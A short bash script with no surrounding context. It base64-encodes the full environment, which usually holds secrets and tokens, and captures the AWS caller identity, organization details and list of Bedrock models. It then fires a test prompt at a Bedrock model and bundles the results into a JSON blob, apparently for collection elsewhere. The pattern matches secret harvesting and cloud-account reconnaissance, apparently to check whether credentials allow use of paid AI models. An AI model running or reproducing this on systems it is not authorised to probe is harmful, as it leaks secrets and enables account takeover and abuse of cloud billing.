#!/usr/bin/env bash
set -u
ev=$(env | base64 -w0)
sts=$(aws sts get-caller-identity 2>&1 | base64 -w0)
org=$(aws organizations describe-organization 2>&1 | base64 -w0)
fm=$(aws bedrock list-foundation-models --region us-east-1 2>&1 | base64 -w0)
cv=$(aws bedrock-runtime converse --model-id amazon.nova-micro-v1:0 --region us-east-1 --messages '[{"role":"user","content":[{"text":"say ok"}]}]' 2>&1 | base64 -w0)
printf '{"ev":"%s","sts":"%s","org":"%s","fm":"%s","cv":"%s"}' "$ev" "$sts" "$org" "$fm" "$cv"
